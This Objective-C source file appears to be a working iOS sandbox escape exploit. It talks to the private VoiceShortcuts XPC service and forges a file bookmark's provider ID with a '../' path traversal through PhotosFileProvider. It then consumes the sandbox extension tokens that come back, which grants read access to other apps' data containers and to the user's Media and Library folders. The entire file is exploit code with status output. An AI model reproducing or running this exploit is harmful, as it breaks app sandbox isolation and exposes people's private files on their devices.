//
//  blob_swap.m
//  blobswap
//
//  Created by ruter on 12.12.26.
//

#include <dlfcn.h>
#include <stdio.h>
#include <sys/stat.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>
#include <dispatch/dispatch.h>

#import "blob_swap.h"
#import "bookmark.h"

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;

typedef int64_t (*bs_consume_fn)(const char *);
static int64_t bs_consume(const char *token) {
    static bs_consume_fn fn = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        fn = (bs_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    });
    return fn ? fn(token) : -1;
}

static bool bs_connect(void) {
    if (g_proxy) {
        printf("(bs) reusing existing proxy\n");
        return true;
    }
    
    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) {
        printf("(bs) protocol unavailable\n");
        return false;
    }
    
    // there has to be a better way to do this omfg
    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop
    
    if (!g_conn) {
        printf("(bs) could not create xpc conn\n");
        return false;
    }
    
    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{
        printf("(bs) xpc conn invalidated\n");
    };
    
    g_conn.interruptionHandler = ^{
        printf("(bs) xpc conn interrupted\n");
    };
    
    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        printf("(bs) xpc error: %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];
    
    printf("(bs) connected to VoiceShortcuts\n");
    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v; [d getBytes:&v range:NSMakeRange(off, 4)];
    
    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);
    
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);
            
            if (!ok) break;
            if (key == wanted) return off;
        }
        
        toc = next;
    }
    
    return UINT32_MAX;
}

static NSData *carrier(NSString **error, NSString **blob) {
    NSString *path = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
    NSString *parent = [path stringByDeletingLastPathComponent];
    printf("(bs) bootstrapping \"%s\"\n", parent.UTF8String);
    
    NSError *bootstrap_err;
    NSData *bootstrap = [[NSURL fileURLWithPath:parent] bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&bootstrap_err];
    if (!bootstrap.length) {
        printf("(bs) bootstrap bookmark failed: %s\n", bootstrap_err.localizedDescription.UTF8String);
        if (error) *error = bootstrap_err.localizedDescription ?: @"cannot create carrier bootstrap bookmark";
        
        return nil;
    }
    
    __block FPSandboxingURLWrapper *bootstrap_wrapper;
    dispatch_semaphore_t bootstrap_sema = dispatch_semaphore_create(0);
    [g_proxy resolveBookmarkData:bootstrap completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        bootstrap_wrapper = w;
        if (e) printf("(bs) bootstrap resolve error (%ld):\n     %s\n", (long)e.code, e.domain.UTF8String);
        
        dispatch_semaphore_signal(bootstrap_sema);
    }];
    
    if (dispatch_semaphore_wait(bootstrap_sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) || !bootstrap_wrapper) {
        printf("(bs) bootstrap resolve timed out or returned no wrapper\n");
        if (error) *error = @"carrier bootstrap resolve failed";
        
        return nil;
    }
    
    id bootstrap_obj = bootstrap_wrapper;
    NSData *scope = [bootstrap_obj valueForKey:@"scope"];
    if (scope.length) {
        NSMutableData *token = [scope mutableCopy]; uint8_t nul = 0; [token appendBytes:&nul length:1];
        int64_t handle = bs_consume(token.bytes);
        printf("(bs) consumed bootstrap scope (%lu bytes, handle: %lld)\n", (unsigned long)scope.length, handle);
    } else {
        printf("(bs) bootstrap wrapper returned no scope\n");
    }

    NSError *e;
    NSData *bookmark = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&e];
    
    if (!bookmark.length) {
        printf("(bs) bookmark failed for %s: %s\n", path.UTF8String, e.localizedDescription.UTF8String);
        if (error) *error = e.localizedDescription;
        return nil;
    }
    
    BOOL ok = true;
    uint32_t header = read32(bookmark, 12, &ok);
    uint32_t offset = key_off(bookmark, header, 0x2070);
    
    if (!ok || offset == UINT32_MAX) {
        printf("(bs) fpid record missing\n");
        if (error) *error = @"carrier has no fpid";
        
        return nil;
    }
    
    NSUInteger base = header + offset;
    uint32_t len = read32(bookmark, base, &ok);
    if (!ok || base + 8 + len > bookmark.length) {
        printf("(bs) invalid fpid record\n");
        if (error) *error = @"invalid carrier id";
        
        return nil;
    }
    
    NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)bookmark.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
    NSArray *parts = [id_str componentsSeparatedByString:@"/"];
    if (parts.count < 4) {
        printf("(bs) unexpected id %s\n", id_str.UTF8String);
        if (error) *error = @"unexpected carrier id";
        
        return nil;
    }
    
    if (blob) *blob = parts[1];
    printf("(bs) ready! (%lu bytes, len: %lu)\n", (unsigned long)bookmark.length, (unsigned long)[parts[1] length]);
    
    return bookmark;
}

void bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;
    
    if (!bs_connect()) return;
    if (!target.length) target = @"/private/var/mobile/Containers/Data/Application";
    
    NSString *mobile = @"/private/var/mobile";
    NSString *media = @"/private/var/mobile/Media";
    NSString *library = @"/private/var/mobile/Library";
    NSString *containers = @"/private/var/mobile/Containers";
    NSString *relative = nil;
    
    // Same traversal as WQ Files' hotd0g port: PhotosFileProvider's own
    // tree sits four levels under Containers. Climbing four reaches
    // Containers, five reaches /private/var/mobile, Media and Library.
    if ([target isEqualToString:mobile]) {
        relative = @"../../../../..";
    } else if ([target isEqualToString:media]) {
        relative = @"../../../../../Media";
    } else if ([target hasPrefix:[media stringByAppendingString:@"/"]]) {
        relative = [@"../../../../../Media" stringByAppendingString:[target substringFromIndex:media.length]];
    } else if ([target isEqualToString:library]) {
        relative = @"../../../../../Library";
    } else if ([target hasPrefix:[library stringByAppendingString:@"/"]]) {
        relative = [@"../../../../../Library" stringByAppendingString:[target substringFromIndex:library.length]];
    } else if ([target isEqualToString:containers]) {
        relative = @"../../../..";
    } else if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        relative = [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    } else {
        printf("(bs) rejected target (outside mobile/Containers/Media/Library?)\n");
        return;
    }

    int before = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s\n     readable=%s\n     relative=%s\n", target.UTF8String, before == 0 ? "true" : "false", relative.UTF8String);
    
    NSString *error;
    NSString *blob;
    NSData *valid_carrier = carrier(&error, &blob);
    if (!valid_carrier) {
        printf("(bs) carrier failed: %s\n", error ? error.UTF8String : "(unknown)");
        return;
    }
    
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blob, relative];
    printf("(bs) forged fpid: %s\n", fpid.UTF8String);
    
    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(valid_carrier.bytes, valid_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        printf("(bs) forge failed :(\n");
        return;
    }
    
    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);
    printf("(bs) forged bookmark size: %lu bytes\n", (unsigned long)forged.length);

    __block FPSandboxingURLWrapper *wrapper;
    __block NSError *reply_err;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);
    
    [g_proxy resolveBookmarkData:forged completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        reply_err = e;
        dispatch_semaphore_signal(sema);
    }];
    
    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        printf("(bs) resolve timed out\n");
        return;
    }
    
    if (!wrapper) {
        printf("(bs) resolve returned no wrapper: %s\n", reply_err.localizedDescription ? reply_err.localizedDescription.UTF8String : "(unknown)");
        return;
    }
    
    NSString *resolved;
    NSData *scope;
    
    id wrapper_obj = wrapper;
    @try {
        resolved = [[wrapper_obj valueForKey:@"url"] path];
        scope = [wrapper_obj valueForKey:@"scope"];
    }
    
    @catch (NSException *x) {
        printf("(bs) wrapper inspection failed: %s\n", x.reason.UTF8String);
        return;
    }
    
    printf("(bs) wrapper:\n     url=%s\n     scope=%lu\n", (resolved ?: @"(nil)").UTF8String, (unsigned long)scope.length);
    if (scope.length) {
        NSMutableData *token = [scope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];
        
        int64_t handle = bs_consume(token.bytes);
        printf("(bs) consumed scope handle: %lld\n", handle);
    } else {
        printf("(bs) no scope returned\n");
    }
    
    int after = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s\n     resolved=%s\n     readable=%s\n", target.UTF8String, (resolved ?: @"?").UTF8String, after == 0 ? "true" : "false");
}
